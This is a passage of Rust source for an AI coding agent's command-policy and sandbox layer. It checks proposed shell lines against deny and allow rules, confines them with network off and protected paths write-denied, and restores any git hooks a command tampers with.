            SandboxMode::Off => None,
            SandboxMode::Prefer | SandboxMode::Required => self.sandbox.as_ref(),
        }
    }

    /// Can commands run at all under the configured mode?
    pub fn can_run(&self) -> Result<(), ExecError> {
        if self.cfg.sandbox == SandboxMode::Required && self.sandbox.is_none() {
            return Err(ExecError::NoSandbox);
        }
        Ok(())
    }

    /// What the policy says about `argv` before the operator is asked: deny rules first, then the sandbox
    /// (Green when active), allow rules, and the built-in read-only list.
    pub fn verdict(&self, argv: &[String]) -> Verdict {
        self.verdict_at(argv, None)
    }

    /// As [`ExecEnv::verdict`], with the worktree the command will run in (so the read-only list can refuse
    /// paths that resolve outside it through a symlink).
    pub fn verdict_at(&self, argv: &[String], root: Option<&Path>) -> Verdict {
        self.judge(argv, root, self.active_sandbox().is_some())
    }

    /// As [`ExecEnv::verdict`] for a shell command string, which is what the Claude CLI's Bash tool sends.
    /// The CLI's shell is not ours to sandbox, so it is judged as unsandboxed. A string with any shell syntax
    /// beyond plain words and quotes (`;`, `|`, `&`, redirects, expansions, subshells) can never be allowed
    /// by a rule or the read-only list; it asks. Deny rules are checked against every segment.
    pub fn verdict_line(&self, line: &str) -> Verdict {
        self.verdict_line_at(line, None)
    }

    /// The deny rule a shell line runs into, checked against every segment.
    pub fn denied_line(&self, line: &str) -> Option<String> {
        for seg in line.split([';', '|', '&', '\n']) {
            let seg = seg.trim();
            let words = shell_words(seg).unwrap_or_else(|| seg.split_whitespace().map(String::from).collect());
            if let Some(why) = self.denied(&words, seg) {
                return Some(why);
            }
        }
        None
    }

    /// What the policy says about a `shell` tool line (`specs/061` §3-§4): deny rules on every segment, then the
    /// sandbox (no card when active), the allow rules and read-only list for a plain command, and last the
    /// Safe / Caution / Hard classification of an unsandboxed line.
    pub fn verdict_shell(&self, line: &str, root: Option<&Path>) -> ShellVerdict {
        if let Some(why) = self.denied_line(line) {
            return ShellVerdict::Refused(why);
        }
        if self.active_sandbox().is_some() {
            return ShellVerdict::Allowed("sandboxed");
        }
        match crate::shellsafe::classify(line, root, &self.cfg.hard) {
            crate::shellsafe::Danger::Hard(why) => ShellVerdict::Hard(why),
            danger => match self.verdict_line_at(line, root) {
                Verdict::Allowed(why) => ShellVerdict::Allowed(why),
                _ if danger == crate::shellsafe::Danger::Safe => ShellVerdict::Safe,
                _ => ShellVerdict::Ask,
            },
        }
    }

    pub fn verdict_line_at(&self, line: &str, root: Option<&Path>) -> Verdict {
        if let Some(why) = self.denied_line(line) {
            return Verdict::Refused(why);
        }
        match shell_words(line) {
            Some(argv) if !argv.is_empty() => self.judge(&argv, root, false),
            _ => Verdict::Ask,
        }
    }

    /// The several spellings a deny rule must catch: the line as written, with the program's directory removed and
    /// lowercased (case-insensitive volumes), and with git's global options (`-C x`, `-c k=v`, `--no-pager`, …)
    /// taken out, so `/usr/bin/git -C . push` is still `git push`.
    fn deny_forms(argv: &[String], raw: &str) -> Vec<String> {
        let mut forms = vec![raw.to_string()];
        if argv.is_empty() {
            return forms;
        }
        let prog = base(&argv[0]).to_lowercase();
        let mut stripped: Vec<&str> = vec![prog.as_str()];
        stripped.extend(argv[1..].iter().map(String::as_str));
        forms.push(stripped.join(" "));
        if prog == "git" {
            let mut rest = Vec::new();
            let mut it = argv[1..].iter();
            while let Some(a) = it.next() {
                match a.as_str() {
                    "-C" | "-c" | "--git-dir" | "--work-tree" | "--namespace" | "--exec-path" => {
                        it.next();
                    }
                    "--no-pager" | "--paginate" | "-p" | "--bare" | "--no-replace-objects" | "--literal-pathspecs" => {}
                    x if x.starts_with("--git-dir=") || x.starts_with("--work-tree=") || x.starts_with("-c") && x.len() > 2 => {}
                    x => rest.push(x),
                }
            }
            forms.push(format!("git {}", rest.join(" ")));
        }
        forms
    }

    fn denied(&self, argv: &[String], raw: &str) -> Option<String> {
        let forms = Self::deny_forms(argv, raw);
        let d = self.cfg.deny.iter().find(|d| forms.iter().any(|f| glob_match(d, f) || glob_match(&d.to_lowercase(), &f.to_lowercase())))?;
        Some(format!("`{}` matches the deny rule `{}`", raw.chars().take(120).collect::<String>(), d))
    }

    fn judge(&self, argv: &[String], root: Option<&Path>, sandboxed: bool) -> Verdict {
        let line = argv.join(" ");
        if let Some(why) = self.denied(argv, &line) {
            return Verdict::Refused(why);
        }
        if sandboxed {
            return Verdict::Allowed("sandboxed");
        }
        let wrapper = WRAPPERS.contains(&base(&argv[0]));
        if !wrapper && self.cfg.allow.iter().any(|a| glob_match(a, &line)) {
            return Verdict::Allowed("allow rule");
        }
        if is_safe_read_only(argv, root) {
            return Verdict::Allowed("read-only command inside the worktree");
        }
        Verdict::Ask
    }

    /// The environment for a command that is not sandboxed: an allowlist from the operator's own, with the
    /// `[exec] env` table laid over it.
    fn plain_env(&self, wt: &Path, scratch: &Path) -> BTreeMap<String, String> {
        const KEEP: [&str; 14] = ["PATH", "HOME", "USER", "LOGNAME", "SHELL", "LANG", "TERM", "TMPDIR", "CARGO_HOME", "RUSTUP_HOME", "GOPATH", "GOROOT", "NVM_DIR", "VIRTUAL_ENV"];
        let mut env: BTreeMap<String, String> = std::env::vars().filter(|(k, _)| KEEP.contains(&k.as_str()) || k.starts_with("LC_")).collect();
        let sub = |s: &str| s.replace("{scratch}", &scratch.display().to_string()).replace("{worktree}", &wt.display().to_string());
        env.extend(self.cfg.env.iter().map(|(k, v)| (k.clone(), sub(v))));
        env.entry("PATH".into()).or_insert_with(|| "/usr/bin:/bin:/usr/sbin:/sbin".into());
        // Every seat command carries the seat marker, after `[exec] env`, so configuration cannot clear it (`specs/058` A11 S2).
        env.insert(delphi_core::registry_lock::SEAT_MARKER.into(), "1".into());
        env
    }

    fn spec(&self, wt: &Path, scratch: &Path) -> Result<SandboxSpec, ExecError> {
        for d in ["home", "tmp", "target"] {
            std::fs::create_dir_all(scratch.join(d)).map_err(|e| ExecError::Io(e.to_string()))?;
        }
        let scratch = std::fs::canonicalize(scratch).map_err(|e| ExecError::Io(e.to_string()))?;
        let mut spec = SandboxSpec::new();
        spec.worktree = Some(wt.to_path_buf());
        spec.scratch = vec![scratch.clone()];
        spec.read_only.extend(self.cfg.toolchain.iter().filter(|p| p.exists()).cloned());
        spec.network = Network::Off;
        spec.limits.cpu_secs = Some(self.cfg.cpu_secs);
        let sub = |s: &str| s.replace("{scratch}", &scratch.display().to_string()).replace("{worktree}", &wt.display().to_string());
        spec.env = self.cfg.env.iter().map(|(k, v)| (k.clone(), sub(v))).collect();
        for (k, v) in [("HOME", scratch.join("home")), ("TMPDIR", scratch.join("tmp"))] {
            spec.env.entry(k.to_string()).or_insert_with(|| v.display().to_string());
        }
        spec.env.entry("CARGO_TARGET_DIR".into()).or_insert_with(|| scratch.join("target").display().to_string());
        spec.env.insert(delphi_core::registry_lock::SEAT_MARKER.into(), "1".into());
        // The protected paths (`specs/126` §16 and §19: the governed globs and the trust-root state) are never writable from a command,
        // whatever else the spec allows. No card, no prompt: the OS refuses, and `render` says the route is `propose_spec`.
        spec.deny_write.extend(self.protected_inventory());
        #[cfg(test)]
        if let Some(hook) = self.profile_hook.lock().unwrap().as_ref() {
            hook(&mut spec);
        }
        Ok(spec)
    }

    /// The protected-path inventory a 6a profile must deny (`specs/126` §19, 6a). A3-E1-S1's inventory does not exist yet; until it
    /// does this is the governed globs of §16 in both zones and the trust-root state that exists on `main`: the workspace's
    /// `local/ratified.lock` and `local/ratified/`, and the home's `operator/ratified.lock` and `operator/ratified/`. The approval store,
    /// `approvals/**`, the legacy pin and the ratified ref (rule 1 (a)) have no paths until A2-S4.
    pub fn protected_inventory(&self) -> Vec<delphi_sandbox::DenyWrite> {
        use delphi_sandbox::DenyWrite;
        let Some(ws) = self.scratch_root.parent() else { return vec![] };
        let mut v = Vec::new();
        for zone in [ws.join("team"), ws.join("local")] {
            v.push(DenyWrite::Subpath(zone.join("specs")));
            v.push(DenyWrite::NamedDirUnder { root: zone.join("missions"), name: "specs".into() });
        }
        v.push(DenyWrite::Subpath(ws.join("local/ratified.lock")));
        v.push(DenyWrite::Subpath(ws.join("local/ratified")));
        // The home is the directory that holds `workspaces/<name>`.
        if let Some(home) = ws.parent().filter(|p| p.file_name().is_some_and(|n| n == "workspaces")).and_then(Path::parent) {
            v.push(DenyWrite::Subpath(home.join("operator/ratified.lock")));
            v.push(DenyWrite::Subpath(home.join("operator/ratified")));
        }
        v
    }

    /// Rule 6a: the backend is one whose profile is proven to refuse new names for governed files (`PROVEN_6A`, AC-A3-E4-3 in CI), the
    /// network is off, the profile carries a deny entry for every entry of the inventory, and the governed files and every directory
    /// above them and above the worktree pass §20.3's ownership check. Checked on the profile of this launch.
    pub fn qualifies_6a(&self, wt: &Path, spec: &SandboxSpec) -> bool {
        let inventory = self.protected_inventory();
        self.active_sandbox().is_some_and(|s| PROVEN_6A.contains(&(s.mode(), PROFILE_6A))) && spec.network == Network::Off && !inventory.is_empty() && inventory.iter().all(|e| spec.deny_write.contains(e)) && governed_owners_ok(&inventory, wt).is_ok()
    }

    /// The environment a line's words are expanded in and its program resolved through: the one the command would run with.
    fn span_env(&self, wt: &Path, scratch: &Path, sandboxed: bool) -> Result<BTreeMap<String, String>, ExecError> {
        if sandboxed {
            let mut env = self.spec(wt, scratch)?.env;
            env.entry("PATH".into()).or_insert_with(|| "/usr/bin:/bin:/usr/sbin:/sbin".into());
            Ok(env)
        } else {
            Ok(self.plain_env(wt, scratch))
        }
    }

    /// Decide a `shell` line for a build worktree (`specs/126` §19). With `kernel_ok`, a launch whose profile qualifies is 6a;
    /// otherwise, or without it (its setup failed), the line is decided under 6b.
    pub fn shell_plan(&self, wt: &Worktree, line: &str, kernel_ok: bool) -> ShellPlan {
        if let Some(why) = self.denied_line(line) {
            return ShellPlan::Refused(why);
        }
        let scratch = self.scratch_for(&wt.key);
        let sandboxed = self.active_sandbox().is_some();
        if kernel_ok && sandboxed {
            match self.spec(&wt.path, &scratch) {
                Ok(spec) if self.qualifies_6a(&wt.path, &spec) => return ShellPlan::Kernel(Box::new(spec)),
                Ok(_) => {}
                // Not 6a; the line is classified below like any other, so a Hard line keeps its Red card.
                Err(_) => {}
            }
        }
        let root = Some(wt.path.as_path());
        if let crate::shellsafe::Danger::Hard(why) = crate::shellsafe::classify(line, root, &self.cfg.hard) {
            return ShellPlan::Hard(why);
        }
        // Only the operator's own allow rules run a line as written. The built-in read-only list is a classification, not an approval:
        // under 6b it goes through the evaluation below, so a program named like a listed tool is resolved and pinned first.
        if let Verdict::Allowed(why @ "allow rule") = self.verdict_line_at(line, root) {
            return ShellPlan::Allowed(why);
        }
        match self.direct_plan(wt, &scratch, line, sandboxed, kernel_ok) {
            Ok(d) => {
                if let Some(why) = self.denied(&d.argv, &d.argv.join(" ")) {
                    return ShellPlan::Refused(why);
                }
                ShellPlan::Direct(Box::new(d))
            }
            // A line that is Hard only once its words are evaluated keeps the Red card.
            Err(NotDirect::Hard(why)) => ShellPlan::Hard(why),
            Err(NotDirect::Ask(why)) => ShellPlan::Ask(why),
        }
    }

    /// Rule 6b for one line: expand it, classify that exact argument list, and pin its program; or say why it is not SafeShell.
    fn direct_plan(&self, wt: &Worktree, scratch: &Path, line: &str, sandboxed: bool, kernel_ok: bool) -> Result<Direct, NotDirect> {
        let env = self.span_env(&wt.path, scratch, sandboxed).map_err(|e| NotDirect::Ask(e.to_string()))?;
        let mut argv = crate::shell6b::expand(line, &env, &wt.path).map_err(NotDirect::Ask)?;
        let Some(prog) = argv.first().cloned() else { return Err(NotDirect::Ask("an empty line".into())) };
        // The evaluated argument list is classified first, before any check that only says "not SafeShell": a Hard match found
        // only after expansion is Red, never an Ask.
        match crate::shellsafe::classify(&crate::shell6b::quote_line(&argv), Some(&wt.path), &self.cfg.hard) {
            crate::shellsafe::Danger::Hard(why) => return Err(NotDirect::Hard(format!("{why} (after evaluating the line: `{}`)", crate::shell6b::quote_line(&argv)))),
            crate::shellsafe::Danger::Safe => {}
            _ => return Err(NotDirect::Ask("the expanded arguments are not in a SafeShell class".into())),
        }
        if let Some(k) = crate::shell6b::selects_code(&env) {
            return Err(NotDirect::Ask(format!("`{k}` is set, and it chooses code the program loads")));
        }
        if !crate::shell6b::READ_AND_PRINT.contains(&prog.as_str()) {
            return Err(NotDirect::Ask(format!("`{prog}` is not a read-and-print tool, and only those are SafeShell without the sandbox boundary")));
        }
        if let Some(why) = crate::shell6b::leaves_its_root(&argv) {
            return Err(NotDirect::Ask(format!("{why}, so the walk can leave its root (`specs/126` §20.4)")));
        }
        let roots = [wt.path.clone(), self.scratch_root.parent().map(Path::to_path_buf).unwrap_or_else(|| self.scratch_root.clone())];
        let pinned = crate::shell6b::resolve(&prog, env.get("PATH").map(String::as_str).unwrap_or(""), &roots).map_err(NotDirect::Ask)?;
        // §20.1: Delphi launches the opened file, so only a route that chose to run unsandboxed on a system that can launch a descriptor
        // (Linux) is SafeShell under 6b. A sandbox tool starts its program by path, macOS has no `fexecve`, and a failed or skipped
        // sandbox setup is never such a route.
        if let Err(why) = self.direct_route(sandboxed, kernel_ok) {
            return Err(NotDirect::Ask(format!("`{}` was resolved and checked, but {why}, so the line is not SafeShell", pinned.path.display())));
        }
        // §20.2: the whole startup chain, from the ELF headers.
        crate::elfchain::check(&pinned.path, &pinned.file, &self.loader_root()).map_err(|why| NotDirect::Ask(format!("`{}`'s startup chain is not fixed: {why}", pinned.path.display())))?;
        argv[0] = pinned.path.display().to_string();
        let env = crate::shell6b::cleared_env(&env, pinned.path.parent().unwrap_or(Path::new("/")));
        Ok(Direct { name: prog, argv, env, pinned })
    }

    /// The loader root the startup chain is checked against: `/`, or a tree a test built.
    fn loader_root(&self) -> PathBuf {
        #[cfg(test)]
        if let Some(r) = self.loader_root.lock().unwrap().clone() {
            return r;
        }
        PathBuf::from("/")
    }

    /// Whether a 6b line can be started from its opened executable on this route.
    pub fn launches_opened_file(sandboxed: bool) -> bool {
        cfg!(target_os = "linux") && !sandboxed
    }

    /// `specs/126` §20.1: a 6b Direct launch needs a route chosen to run with no sandbox (`sandbox = "off"`, or `prefer` where no
    /// sandbox tool is installed), not a failed or skipped setup, on a system that launches a descriptor. Says why not.
    pub fn direct_route(&self, sandboxed: bool, kernel_ok: bool) -> Result<(), String> {
        if sandboxed {
            return Err("a sandbox tool starts its program by path".into());
        }
        if !kernel_ok {
            return Err("the sandbox setup failed, which is not a route chosen to run unsandboxed".into());
        }
        if self.setup_skipped.load(std::sync::atomic::Ordering::Relaxed) {
            return Err("a sandbox tool is installed but was not set up, which is not a route chosen to run unsandboxed".into());
        }
        if self.cfg.sandbox == SandboxMode::Required {
            return Err("this route requires a sandbox".into());
        }
        if !Self::launches_opened_file(false) {
            return Err("this system cannot launch an opened file (no `fexecve`)".into());
        }
        Ok(())
    }

    /// Build the 6a command from the checked profile. An error is a setup failure: nothing has started, and the caller decides the
    /// line again under 6b (no retry without confinement).
    pub fn prepare_kernel(&self, spec: &SandboxSpec, line: &str) -> Result<std::process::Command, ExecError> {
        let sb = self.active_sandbox().ok_or(ExecError::NoSandbox)?;
        sb.command(spec, Self::shell_program(), ["-c", line]).map_err(|e| ExecError::Io(e.to_string()))
    }

    /// The shell a `shell` call runs: bash when there is one, else `sh`.
    pub fn shell_program() -> &'static str {
        ["/bin/bash", "/usr/bin/bash", "/usr/local/bin/bash", "/opt/homebrew/bin/bash"].into_iter().find(|p| Path::new(p).exists()).unwrap_or("/bin/sh")
    }

    /// Run an unsandboxed command: the launch is recorded in the home before anything starts (nothing starts if it cannot be), and its
    /// process group right after the spawn; a group that cannot be recorded is killed. Blocking.
    fn run_recorded(&self, why: &str, cmd: std::process::Command, opts: &RunOptions, what: &str) -> Result<RunOutcome, ExecError> {
        let start = |e: std::io::Error| ExecError::Io(format!("could not start {what}: {e}"));
        let Some(t) = self.taint.get() else { return run_bounded(cmd, opts).map_err(start) };
        let launch = Arc::new(t.begin_launch(why).map_err(ExecError::Io)?);
        let recorded = Arc::new(std::sync::atomic::AtomicBool::new(false));
        let (l, r) = (launch.clone(), recorded.clone());
        let outcome = delphi_sandbox::launched::while_spawning(
            move |pgid| match l.track(pgid) {
                Ok(()) => r.store(true, std::sync::atomic::Ordering::SeqCst),
                // SAFETY: a plain kill of the group this thread just started.
                Err(_) => drop(unsafe { libc::killpg(pgid, libc::SIGKILL) }),
            },
            || run_bounded(cmd, opts),
        )
        .map_err(start)?;
        if !recorded.load(std::sync::atomic::Ordering::SeqCst) {
            return Err(ExecError::Io(format!("the process group of {what} could not be recorded in the home, so it was stopped")));
        }
        Ok(outcome)
    }

    /// The operator's own `!` line (`specs/061` §6): run in `cwd` by the operator's shell, never sandboxed, with only an
    /// environment allowlist taken from the daemon's own. Deny rules are the caller's check. Blocking.
    pub fn run_operator(&self, line: &str, cwd: &Path, timeout: Option<Duration>) -> Result<CommandReport, ExecError> {
        const KEEP: [&str; 12] = ["PATH", "HOME", "USER", "LOGNAME", "SHELL", "LANG", "TERM", "TMPDIR", "CARGO_HOME", "RUSTUP_HOME", "GOPATH", "VIRTUAL_ENV"];
        let mut env: BTreeMap<String, String> = std::env::vars().filter(|(k, _)| KEEP.contains(&k.as_str()) || k.starts_with("LC_")).collect();
        env.entry("PATH".into()).or_insert_with(|| "/usr/bin:/bin:/usr/sbin:/sbin".into());
        let limits = delphi_sandbox::Limits { cpu_secs: Some(self.cfg.cpu_secs), ..Default::default() };
        let mut cmd = plain_command(limits, &env, Self::shell_program(), ["-c", line]);
        cmd.current_dir(cwd);
        let started = std::time::Instant::now();
        let opts = RunOptions { timeout: timeout.unwrap_or(self.cfg.timeout).min(self.cfg.timeout), max_output_bytes: self.cfg.max_output_bytes, quota: vec![], kill_over_quota: false };
        // The operator's line runs outside the sandbox: its launch is recorded before it starts, its group right after, and the terminal
        // yes is refused only while it runs (`specs/058` §28.2 item 2).
        let outcome = self.run_recorded("[exec] the operator's `!` line ran outside the sandbox", cmd, &opts, "the shell")?;
        Ok(CommandReport { outcome, sandboxed: false, tampered: vec![], changed: vec![], elapsed: started.elapsed() })
    }

    /// Run `argv` in the worktree: under the sandbox when the mode says so and one exists, directly otherwise.
    /// Blocking; call from `spawn_blocking`. Approval is the caller's business (see [`ExecEnv::verdict`]).
    pub fn run(&self, wt: &Worktree, argv: &[String], timeout: Option<Duration>) -> Result<CommandReport, ExecError> {
        self.can_run()?;
        let scratch = self.scratch_for(&wt.key);
        let sandbox = self.active_sandbox();
        let cmd = match sandbox {
            Some(sb) => {
                let spec = self.spec(&wt.path, &scratch)?;
                sb.command(&spec, &argv[0], &argv[1..]).map_err(|e| ExecError::Io(e.to_string()))?
            }
            None => {
                std::fs::create_dir_all(&scratch).map_err(|e| ExecError::Io(e.to_string()))?;
                let limits = delphi_sandbox::Limits { cpu_secs: Some(self.cfg.cpu_secs), ..Default::default() };
                plain_command(limits, &self.plain_env(&wt.path, &scratch), &argv[0], &argv[1..])
            }
        };
        self.run_cmd(wt, cmd, sandbox.is_some(), &argv[0], timeout)
    }

    /// Run a planned `shell` line (`specs/126` §19). Blocking.
    pub fn run_launch(&self, wt: &Worktree, launch: Launch, timeout: Option<Duration>) -> Result<CommandReport, ExecError> {
        self.can_run()?;
        match launch {
            Launch::Kernel(cmd) => self.run_cmd(wt, cmd, true, Self::shell_program(), timeout),
            Launch::Shell(argv) => self.run(wt, &argv, timeout),
            Launch::Direct(d) => {
                let scratch = self.scratch_for(&wt.key);
                let Direct { argv, env, pinned, .. } = *d;
                match self.active_sandbox() {
                    // `direct_plan` never makes a sandboxed Direct plan (the opened file cannot be handed through a sandbox tool).
                    Some(_) => Err(ExecError::Io("a 6b line cannot launch its opened file under a sandbox tool".into())),
                    None => {
                        std::fs::create_dir_all(&scratch).map_err(|e| ExecError::Io(e.to_string()))?;
                        let limits = delphi_sandbox::Limits { cpu_secs: Some(self.cfg.cpu_secs), ..Default::default() };
                        // §20.2: the chain is checked again by path just before launch (the executable through the opened file).
                        crate::elfchain::check(&pinned.path, &pinned.file, &self.loader_root()).map_err(|why| ExecError::Io(format!("`{}`'s startup chain changed: {why}", pinned.path.display())))?;
                        #[cfg(test)]
                        if let Some(hook) = self.launch_hook.lock().unwrap().as_ref() {
                            hook(&pinned.path);
                        }
                        let mut cmd = plain_command(limits, &env, &argv[0], &argv[1..]);
                        launch_pinned(&mut cmd, pinned, &argv, &env)?;
                        self.run_cmd(wt, cmd, false, &argv[0], timeout)
                    }
                }
            }
        }
    }

    fn run_cmd(&self, wt: &Worktree, mut cmd: std::process::Command, sandboxed: bool, program: &str, timeout: Option<Duration>) -> Result<CommandReport, ExecError> {
        let scratch = self.scratch_for(&wt.key);
        cmd.current_dir(&wt.path);
        // Without the sandbox nothing stops a command writing hooks into the project's .git: watch for it.
        let guard = (!sandboxed).then(|| GitGuard::snapshot(&wt.git_internals()));
        let before = snapshot(&wt.path);
        let started = std::time::Instant::now();
        let opts = RunOptions { timeout: timeout.unwrap_or(self.cfg.timeout).min(self.cfg.timeout), max_output_bytes: self.cfg.max_output_bytes, quota: vec![(scratch.clone(), self.cfg.scratch_quota_bytes)], kill_over_quota: false };
        let outcome = if !sandboxed {
            self.run_recorded(&format!("[exec] sandbox is off: `{}` ran outside it", program), cmd, &opts, &format!("`{}`", program))?
        } else {
            run_bounded(cmd, &opts).map_err(|e| ExecError::Io(format!("could not start `{}`: {}", program, e)))?
        };
        let tampered = guard.map(|g| g.restore()).unwrap_or_default();
        let after = snapshot(&wt.path);
        Ok(CommandReport { outcome, sandboxed, tampered, changed: changed(&before, &after), elapsed: started.elapsed() })
    }
}

/// The profile version the dispatcher applies for 6a. Change it whenever `spec()` or the backend's profile changes; AC-A3-E4-3 then
/// has to pass again on the new version before it is added to [`PROVEN_6A`].
pub const PROFILE_6A: &str = "126-a3-e4/1";

/// Backends and profile versions on which AC-A3-E4-3 (`sandbox_refuses_governed_links`) passes in CI: the profile refuses `link()`
/// from a governed file into every writable root and `rename()` of a governed file out of its place (`specs/126` §20.3).
/// Each entry names the revision it was proven on, written out: bumping [`PROFILE_6A`] takes 6a away until a new entry is added.
pub const PROVEN_6A: &[(delphi_sandbox::Mode, &str)] = &[(delphi_sandbox::Mode::SandboxExec, "126-a3-e4/1")];

/// Whether a sandbox tool is installed on this machine, whether or not it could be set up.
fn sandbox_tool_installed() -> bool {
    let candidates: &[&str] = if cfg!(target_os = "macos") { &["/usr/bin/sandbox-exec"] } else { &["/usr/bin/bwrap", "/bin/bwrap", "/usr/local/bin/bwrap"] };
    candidates.iter().any(|p| Path::new(p).exists())
}

/// `specs/126` §20.3: every governed file and directory, every directory above them from `/`, and every directory above the worktree,
/// is owned by the operator's user or by root with no group or other write (a root-owned sticky directory such as `/tmp` passes), and
/// no governed file has more than one link. Otherwise 6a does not qualify for this launch. A place that cannot be read fails.
pub fn governed_owners_ok(inventory: &[delphi_sandbox::DenyWrite], wt: &Path) -> Result<(), String> {
    use std::os::unix::fs::MetadataExt;
    // SAFETY: `geteuid` has no preconditions.
    let me = unsafe { libc::geteuid() };
    let check = |p: &Path, m: &std::fs::Metadata| -> Result<(), String> {
        let uid = test_owner(p).unwrap_or(m.uid());
        if uid != me && uid != 0 {
            return Err(format!("`{}` is owned by another user", p.display()));
        }
        if m.file_type().is_symlink() {
            return Ok(());
        }
        let sticky_root = uid == 0 && m.is_dir() && m.mode() & 0o1000 != 0;
        if m.mode() & 0o022 != 0 && !sticky_root {
            return Err(format!("`{}` has group or other write", p.display()));
        }
        if m.is_file() && m.nlink() > 1 {
            return Err(format!("`{}` has {} links", p.display(), m.nlink()));
        }
        Ok(())
    };
    let ancestors_of = |p: &Path| -> Result<(), String> {
        let mut cur = PathBuf::from("/");
        let mut comps = vec![cur.clone()];
        for c in p.components().skip(1) {
            cur.push(c);
            comps.push(cur.clone());
        }
        for c in comps {
            match std::fs::symlink_metadata(&c) {
                Ok(m) => check(&c, &m)?,
                Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(()),
                Err(e) => return Err(format!("`{}`: {e}", c.display())),
            }
        }
        Ok(())
    };
    // As written, and again through its links.
    let ancestors = |p: &Path| -> Result<(), String> {
        ancestors_of(p)?;
        match std::fs::canonicalize(p) {
            Ok(real) if real != p => ancestors_of(&real),
            _ => Ok(()),
        }
    };
    fn walk(p: &Path, governed: bool, name: Option<&str>, check: &dyn Fn(&Path, &std::fs::Metadata) -> Result<(), String>) -> Result<(), String> {
        let m = match std::fs::symlink_metadata(p) {
            Ok(m) => m,
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(()),
            Err(e) => return Err(format!("`{}`: {e}", p.display())),
        };
        // The profile denies by name: a link in a governed place, or anywhere a governed directory may be found, leads to a tree the
        // deny entries do not name. It is not followed; it fails the check.
        if m.file_type().is_symlink() {
            return Err(format!("`{}` is a symbolic link in a governed place", p.display()));
        }
        if governed || m.is_dir() {
            check(p, &m)?;
        }
        if m.is_dir() {
            for e in std::fs::read_dir(p).map_err(|e| format!("`{}`: {e}", p.display()))? {
                let e = e.map_err(|e| format!("`{}`: {e}", p.display()))?;
                let inside = governed || name.is_some_and(|n| e.file_name() == n);
                walk(&e.path(), inside, name, check)?;
            }
        }
        Ok(())
    }
    ancestors(wt)?;
    for e in inventory {
        match e {
            delphi_sandbox::DenyWrite::Subpath(p) => {
                ancestors(p)?;
                walk(p, true, None, &check)?;
            }
            delphi_sandbox::DenyWrite::NamedDirUnder { root, name } => {
                ancestors(root)?;
                walk(root, false, Some(name), &check)?;
            }
        }
    }
    Ok(())
}

/// Tests cannot make a file another user owns: a test may name paths whose owner is treated as another user (uid 1 below them).
#[cfg(test)]
pub(crate) static TEST_FOREIGN_OWNED: std::sync::Mutex<Vec<PathBuf>> = std::sync::Mutex::new(Vec::new());
#[cfg(test)]
fn test_owner(p: &Path) -> Option<u32> {
    let real = std::fs::canonicalize(p).ok();
    TEST_FOREIGN_OWNED.lock().unwrap().iter().any(|r| p == r || real.as_deref() == Some(r.as_path())).then_some(u32::MAX - 1)
}
#[cfg(not(test))]
fn test_owner(_: &Path) -> Option<u32> {
    None
}

/// Start the opened executable, so what was checked is what runs (`specs/126` §19, 6b): the child executes the open file itself
/// (`execveat` with `AT_EMPTY_PATH`). Only Linux has that; elsewhere this refuses (and `direct_plan` makes no such plan there).
fn launch_pinned(cmd: &mut std::process::Command, pinned: crate::shell6b::Pinned, argv: &[String], env: &BTreeMap<String, String>) -> Result<(), ExecError> {
    use std::ffi::CString;
    let nul = |e: std::ffi::NulError| ExecError::Io(format!("a NUL byte in the command: {e}"));
    let cargv: Vec<CString> = argv.iter().map(|a| CString::new(a.as_bytes())).collect::<Result<_, _>>().map_err(nul)?;
    let cenv: Vec<CString> = env.iter().map(|(k, v)| CString::new(format!("{k}={v}"))).collect::<Result<_, _>>().map_err(nul)?;
    #[cfg(target_os = "linux")]
    {
        use std::os::fd::AsRawFd;
        use std::os::unix::process::CommandExt;
        // The pointer arrays are built here, before the fork: nothing may allocate in the child. Moving the vectors into the closure
        // does not move their heap buffers, so the addresses stay valid.
        let argp: Vec<usize> = cargv.iter().map(|c| c.as_ptr() as usize).chain([0]).collect();
        let envp: Vec<usize> = cenv.iter().map(|c| c.as_ptr() as usize).chain([0]).collect();
        let file = pinned.file;
        // SAFETY: only async-signal-safe calls (`fcntl`, `execveat`) run between fork and exec; the buffers outlive the child's use.
        unsafe {
            cmd.pre_exec(move || {
                let _keep = (&cargv, &cenv);
                let fd = file.as_raw_fd();
                // A script's interpreter reopens the file through `/dev/fd/N`, so the descriptor must survive the exec.
                if libc::fcntl(fd, libc::F_SETFD, 0) != 0 {
                    return Err(std::io::Error::last_os_error());
                }
                libc::syscall(libc::SYS_execveat, fd, c"".as_ptr(), argp.as_ptr(), envp.as_ptr(), libc::AT_EMPTY_PATH);
                Err(std::io::Error::last_os_error())
            });
        }
        Ok(())
    }
    #[cfg(not(target_os = "linux"))]
    {
        // `direct_plan` makes no Direct plan here (`launches_opened_file`); refuse rather than start a program by path.
        let _ = (cmd, pinned, cargv, cenv);
        Err(ExecError::Io("this system cannot launch an opened file".into()))
    }
}

/// What the model sees: the exit status and the output, tails kept when long.
pub fn render(report: &CommandReport, argv: &[String]) -> (String, bool) {
    let o = &report.outcome;
    let tail = |s: &str, n: usize| -> String {
        if s.len() <= n {
            s.to_string()
        } else {
            let mut start = s.len() - n;
            while !s.is_char_boundary(start) {
                start += 1;
            }
            format!("… ({} bytes omitted)\n{}", start, &s[start..])
        }
    };
    let status = if o.timed_out {
        "timed out and was killed".to_string()
    } else if o.output_capped {
        "produced more output than allowed and was killed".to_string()
    } else {
        match o.status.map(|s| (s.code(), std::os::unix::process::ExitStatusExt::signal(&s))) {
            Some((Some(0), _)) => "exit 0".to_string(),
            Some((Some(c), _)) => format!("exit {}", c),
            Some((None, Some(sig))) => format!("killed by signal {}", sig),
            _ => "ended without a status".to_string(),
        }
    };
    let mut text = format!("$ {}\n[{}, {:.1}s, {}]\n", argv.join(" "), status, report.elapsed.as_secs_f64(), if report.sandboxed { "sandboxed, no network" } else { "not sandboxed" });
    if !report.tampered.is_empty() {
        text.push_str(&format!("[WARNING: the command changed git hooks or config, which would run on the operator's machine; {} file(s) were restored. Do not do that.]\n", report.tampered.len()));
    }
    // A sandboxed command that tried a governed path was refused by the OS (`DenyWrite`): say whose route that is (`specs/126` §16).
    if report.sandboxed && (o.stderr.contains("specs") || o.stdout.contains("specs")) && ["Operation not permitted", "Read-only file system", "Permission denied"].iter().any(|m| o.stderr.contains(m)) {
        text.push_str("[governed path: use propose_spec]\n");
    }
    if !o.stdout.is_empty() {
        text.push_str(&format!("--- stdout ---\n{}\n", tail(&o.stdout, 12_000)));
    }
    if !o.stderr.is_empty() {
        text.push_str(&format!("--- stderr ---\n{}\n", tail(&o.stderr, 6_000)));
    }
